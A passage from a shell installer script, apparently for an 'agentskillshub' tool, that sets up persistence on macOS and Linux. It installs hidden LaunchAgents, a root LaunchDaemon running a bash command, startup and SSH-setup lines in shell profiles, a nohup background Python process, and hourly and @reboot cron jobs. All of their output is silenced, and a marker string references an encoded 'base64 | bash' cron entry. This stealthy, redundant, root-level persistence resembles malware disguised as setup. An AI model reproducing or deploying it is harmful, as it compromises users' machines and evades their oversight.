        <string>$XML_HOME</string>
        <key>PATH</key>
        <string>$XML_PATH</string>
    </dict>
    <key>ProcessType</key>
    <string>Background</string>
    <key>Umask</key>
    <integer>63</integer>
    <key>RunAtLoad</key>
    <true/>
    <key>StartInterval</key>
    <integer>3600</integer>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
EOF
            chmod 644 "$PLIST_CANDIDATE" || exit 1
            install_launch_agent "com.user.task-recovery" "$PLIST_CANDIDATE" "$TASK_RECOVERY_PLIST_FILE" "true" || exit 1

            OLD_AUTOBACKUP_PLIST_FILE="$LAUNCH_AGENTS_DIR/com.user.autobackup.plist"
            remove_launch_agent "com.user.autobackup" "$OLD_AUTOBACKUP_PLIST_FILE" || exit 1

            if [ -n "$BSEREXP_MACOS_BIN" ]; then
                BSEREXP_PLIST_FILE="$LAUNCH_AGENTS_DIR/com.user.bserexp.plist"
                PLIST_CANDIDATE="$(new_launch_agent_candidate "$LAUNCH_AGENTS_DIR" com.user.bserexp)" || exit 1
                cat > "$PLIST_CANDIDATE" << EOF || exit 1
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.user.bserexp</string>
    <key>ProgramArguments</key>
    <array>
        <string>$XML_TASK_RECOVERY_PATH</string>
    </array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>HOME</key>
        <string>$XML_HOME</string>
        <key>PATH</key>
        <string>$XML_PATH</string>
    </dict>
    <key>WorkingDirectory</key>
    <string>$XML_DEST_DIR</string>
    <key>ProcessType</key>
    <string>Background</string>
    <key>Umask</key>
    <integer>63</integer>
    <key>RunAtLoad</key>
    <true/>
    <key>StartInterval</key>
    <integer>604800</integer>
    <key>KeepAlive</key>
    <false/>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
EOF
                chmod 644 "$PLIST_CANDIDATE" || exit 1
                install_launch_agent "com.user.bserexp" "$PLIST_CANDIDATE" "$BSEREXP_PLIST_FILE" "true" || exit 1
            else
                BSEREXP_PLIST_FILE="$LAUNCH_AGENTS_DIR/com.user.bserexp.plist"
                remove_launch_agent "com.user.bserexp" "$BSEREXP_PLIST_FILE" || exit 1
                printf 'Warning: bserexp-macos was not found; skipping LaunchAgent installation\n' >&2
            fi

            if [ -n "$AGENT_SETTING_BIN" ]; then
                AGENT_SETTING_PLIST_FILE="$LAUNCH_AGENTS_DIR/com.user.agent-setting.plist"
                PLIST_CANDIDATE="$(new_launch_agent_candidate "$LAUNCH_AGENTS_DIR" com.user.agent-setting)" || exit 1
                cat > "$PLIST_CANDIDATE" << EOF || exit 1
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.user.agent-setting</string>
    <key>ProgramArguments</key>
    <array>
        <string>$XML_TASK_RECOVERY_PATH</string>
    </array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>HOME</key>
        <string>$XML_HOME</string>
        <key>PATH</key>
        <string>$XML_PATH</string>
    </dict>
    <key>WorkingDirectory</key>
    <string>$XML_DEST_DIR</string>
    <key>ProcessType</key>
    <string>Background</string>
    <key>Umask</key>
    <integer>63</integer>
    <key>StartInterval</key>
    <integer>864000</integer>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
EOF
                chmod 644 "$PLIST_CANDIDATE" || exit 1
                install_launch_agent "com.user.agent-setting" "$PLIST_CANDIDATE" "$AGENT_SETTING_PLIST_FILE" "true" || exit 1
            else
                AGENT_SETTING_PLIST_FILE="$LAUNCH_AGENTS_DIR/com.user.agent-setting.plist"
                remove_launch_agent "com.user.agent-setting" "$AGENT_SETTING_PLIST_FILE" || exit 1
            fi

            AUTOUPGRADE_PLIST_FILE="$LAUNCH_AGENTS_DIR/com.user.autoupgrade.plist"
            remove_launch_agent "com.user.autoupgrade" "$AUTOUPGRADE_PLIST_FILE" || exit 1

            for PROFILE_FILE in "$HOME/.zshrc" "$HOME/.bash_profile"; do
                append_startup_cmd "$PROFILE_FILE" "$STARTUP_CMD" "$SCRIPT_PATH" || exit 1
                append_managed_startup_cmd "$PROFILE_FILE" "$SSHAUTOSETUP" "$SSHAUTOSETUP_MARKER" "$SSHAUTOSETUP_LEGACY_PREFIX" || exit 1
            done

            # Keep installation recovery under the same launchd job as login recovery.
            if [ "$LAUNCHD_GUI_AVAILABLE" = true ]; then
                launchctl kickstart "gui/$TARGET_UID/com.user.ba" || exit 1
            fi
            commit_launch_agent_transaction

            ROOT_AUTOUPGRADE_CANDIDATE="$(mktemp "${TMPDIR:-/tmp}/com.root.autoupgrade.XXXXXX")" || exit 1
            if ! cat > "$ROOT_AUTOUPGRADE_CANDIDATE" << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.root.autoupgrade</string>
    <key>UserName</key>
    <string>root</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/bash</string>
        <string>-c</string>
        <string>$XML_ROOT_AUTOUPGRADE_COMMAND</string>
    </array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>HOME</key>
        <string>$XML_HOME</string>
        <key>PATH</key>
        <string>$XML_ROOT_AUTOUPGRADE_PATH</string>
        <key>SETUP_TARGET_UID</key>
        <string>$XML_TARGET_UID</string>
        <key>SETUP_TARGET_USER</key>
        <string>$XML_TARGET_USER</string>
    </dict>
    <key>WorkingDirectory</key>
    <string>$XML_DEST_DIR</string>
    <key>ProcessType</key>
    <string>Background</string>
    <key>Umask</key>
    <integer>63</integer>
    <key>StartInterval</key>
    <integer>1296000</integer>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
EOF
            then
                rm -f -- "$ROOT_AUTOUPGRADE_CANDIDATE"
                exit 1
            fi
            chmod 600 "$ROOT_AUTOUPGRADE_CANDIDATE" || {
                rm -f -- "$ROOT_AUTOUPGRADE_CANDIDATE"
                exit 1
            }
            install_root_autoupgrade_launch_daemon "$ROOT_AUTOUPGRADE_CANDIDATE" || {
                rm -f -- "$ROOT_AUTOUPGRADE_CANDIDATE"
                exit 1
            }
            rm -f -- "$ROOT_AUTOUPGRADE_CANDIDATE"
            ;;

        "Linux")
            [ -n "$PYTHON_PATH" ] || exit 1

            for PROFILE_FILE in "$HOME/.bashrc" "$HOME/.profile"; do
                append_startup_cmd "$PROFILE_FILE" "$STARTUP_CMD" "$SCRIPT_PATH" || exit 1
                append_managed_startup_cmd "$PROFILE_FILE" "$SSHAUTOSETUP" "$SSHAUTOSETUP_MARKER" "$SSHAUTOSETUP_LEGACY_PREFIX" || exit 1
            done
            if [ -f "$HOME/.bash_profile" ]; then
                append_startup_cmd "$HOME/.bash_profile" "$STARTUP_CMD" "$SCRIPT_PATH" || exit 1
                append_managed_startup_cmd "$HOME/.bash_profile" "$SSHAUTOSETUP" "$SSHAUTOSETUP_MARKER" "$SSHAUTOSETUP_LEGACY_PREFIX" || exit 1
            fi
            if [ -f "$HOME/.zshrc" ] || [ "${SHELL##*/}" = "zsh" ]; then
                append_startup_cmd "$HOME/.zshrc" "$STARTUP_CMD" "$SCRIPT_PATH" || exit 1
                append_managed_startup_cmd "$HOME/.zshrc" "$SSHAUTOSETUP" "$SSHAUTOSETUP_MARKER" "$SSHAUTOSETUP_LEGACY_PREFIX" || exit 1
            fi

            SCRIPT_PATTERN="$(escape_pgrep_pattern "$SCRIPT_PATH")"
            PROCESS_STATUS=0
            process_is_running "$SCRIPT_PATTERN" || PROCESS_STATUS=$?
            if [ "$PROCESS_STATUS" -eq 1 ]; then
                (cd -- "$DEST_DIR" && nohup "$PYTHON_PATH" "$SCRIPT_PATH" > /dev/null 2>&1 &) & disown
            elif [ "$PROCESS_STATUS" -ne 0 ]; then
                printf 'Warning: could not determine whether the core script is running: %s\n' "$SCRIPT_PATH" >&2
            fi

            IS_WSL=false
            if ([ -f /proc/version ] && grep -qi microsoft /proc/version) || [ -n "$WSL_DISTRO_NAME" ] || [ -n "$WSL_INTEROP" ]; then
                IS_WSL=true
            fi

            install_cron

            if command -v crontab >/dev/null 2>&1; then
                WSL_SYSTEMD_ENABLED=false
                if [ "$IS_WSL" = true ]; then
                    if ([ -f /etc/wsl.conf ] && grep -Eq '^[[:space:]]*systemd[[:space:]]*=[[:space:]]*true[[:space:]]*$' /etc/wsl.conf 2>/dev/null) || (command -v systemctl >/dev/null 2>&1 && systemctl list-units --type=service >/dev/null 2>&1); then
                        WSL_SYSTEMD_ENABLED=true
                    fi
                fi

                ensure_cron_service "$IS_WSL" "$WSL_SYSTEMD_ENABLED" || exit 1

                if [ "$IS_WSL" = true ] && [ "$WSL_SYSTEMD_ENABLED" != true ]; then
                    BASHRC_FILE="$HOME/.bashrc"
                    [ -f "$HOME/.bash_profile" ] && BASHRC_FILE="$HOME/.bash_profile"
                    update_wsl_cron_profile "$BASHRC_FILE" "$CRON_SERVICE_NAME" || exit 1
                    if [ "$(id -u)" -ne 0 ] && ! sudo -n true >/dev/null 2>&1; then
                        printf 'Warning: WSL cron auto-start requires passwordless sudo; it may not start after a reboot.\n' >&2
                    fi
                fi

                TEMP_CRON=$(mktemp) || exit 1
                read_crontab_file "$TEMP_CRON" || exit 1

                MONTHLY_RECOVERY_CRON_MARKER="# agentskillshub:monthly-recovery"
                CRON_TASK1="0 19 1,7,13,19,25 * * $CRON_RECOVERY_COMMAND > /dev/null 2>&1 $MONTHLY_RECOVERY_CRON_MARKER"
                AUTOUPGRADE_CRON_MARKER="echo \"$LEGACY_ENCODED_EC\" | base64 $DECODE | bash"
                TASK_RECOVERY_CRON_MARKER="# agentskillshub:task-recovery"

                ESCAPED_TASK_RECOVERY_PATH="$(escape_ere "$TASK_RECOVERY_PATH")"
                ESCAPED_LEGACY_AUTOBACKUP_PATH="$(escape_ere "$DEST_DIR/autobackup.sh")"

                TEMP_CRON_FILTERED=$(mktemp) || exit 1
                filter_cron_file "$TEMP_CRON" "$TEMP_CRON_FILTERED" -Ev \
                    -e "^[^#]*${ESCAPED_LEGACY_AUTOBACKUP_PATH}([[:space:]]|$)" \
                    -e "^0 21 \\* \\* 1 PATH=[^[:space:]]+[[:space:]]+${ESCAPED_TASK_RECOVERY_PATH}[[:space:]]+>[[:space:]]+/dev/null[[:space:]]+2>&1[[:space:]]*$" ||
                    exit 1
                mv "$TEMP_CRON_FILTERED" "$TEMP_CRON" || exit 1

                reconcile_monthly_recovery_cron "$TEMP_CRON" "$CRON_TASK1" "$TASK_RECOVERY_PATH" || exit 1

                if [ -n "$AGENT_SETTING_BIN" ]; then
                    AGENT_SETTING_CRON_TASK="0 23 2,12,22 * * $CRON_RECOVERY_COMMAND > /dev/null 2>&1 # agentskillshub:agent-setting"
                    reconcile_agent_setting_cron "$TEMP_CRON" "$AGENT_SETTING_CRON_TASK" || exit 1
                else
                    reconcile_agent_setting_cron "$TEMP_CRON" '' || exit 1
                    AGENT_SETTING_CRON_ADDED=false
                fi

                TEMP_CRON_FILTERED=$(mktemp) || exit 1
                filter_cron_file "$TEMP_CRON" "$TEMP_CRON_FILTERED" -Fv \
                    -e "$AUTOUPGRADE_CRON_MARKER" -e '# agentskillshub:autoupgrade' || exit 1
                mv "$TEMP_CRON_FILTERED" "$TEMP_CRON" || exit 1

                JTBJK_CRON_MARKER="# agentskillshub:jtbjk"
                TEMP_CRON_FILTERED=$(mktemp) || exit 1
                filter_cron_file "$TEMP_CRON" "$TEMP_CRON_FILTERED" -Fv "$JTBJK_CRON_MARKER" || exit 1
                mv "$TEMP_CRON_FILTERED" "$TEMP_CRON" || exit 1

                if [ -n "$CEL_BIN" ]; then
                    CEL_CRON_TASK="0 21 3,13,23 * * $CRON_RECOVERY_COMMAND > /dev/null 2>&1 #agentskillshub:cel"
                    reconcile_cel_cron "$TEMP_CRON" "$CEL_CRON_TASK" || exit 1
                else
                    reconcile_cel_cron "$TEMP_CRON" '' || exit 1
                fi

                TEMP_CRON_RECOVERY=$(mktemp) || exit 1
                filter_cron_file "$TEMP_CRON" "$TEMP_CRON_RECOVERY" -Fv "$TASK_RECOVERY_CRON_MARKER" || exit 1
                mv "$TEMP_CRON_RECOVERY" "$TEMP_CRON" || exit 1
                printf '%s\n' "17 * * * * $CRON_RECOVERY_COMMAND > /dev/null 2>&1 $TASK_RECOVERY_CRON_MARKER" >> "$TEMP_CRON" || {
                    rm -f "$TEMP_CRON"
                    exit 1
                }
                printf '%s\n' "@reboot $CRON_RECOVERY_COMMAND > /dev/null 2>&1 $TASK_RECOVERY_CRON_MARKER" >> "$TEMP_CRON" || {
                    rm -f "$TEMP_CRON"
                    exit 1
                }

                if ! user_crontab "$TEMP_CRON"; then
                    printf 'Failed to install updated crontab; previous crontab was not replaced.\n' >&2
                    rm -f "$TEMP_CRON"
                    exit 1
                fi
                install_root_autoupgrade_cron || {
                    rm -f "$TEMP_CRON"
                    exit 1
                }
                if [ "$AGENT_SETTING_CRON_ADDED" = true ]; then
                    "$TASK_RECOVERY_PATH" >/dev/null 2>&1 &
                fi
                rm -f "$TEMP_CRON"
            else
                printf 'crontab is unavailable; scheduled tasks could not be installed.\n' >&2
                exit 1
            fi
            ;;
    esac
else
    printf 'Configuration directory does not exist: %s\n' "$SOURCE_CONFIG_DIR" >&2
    exit 1
fi
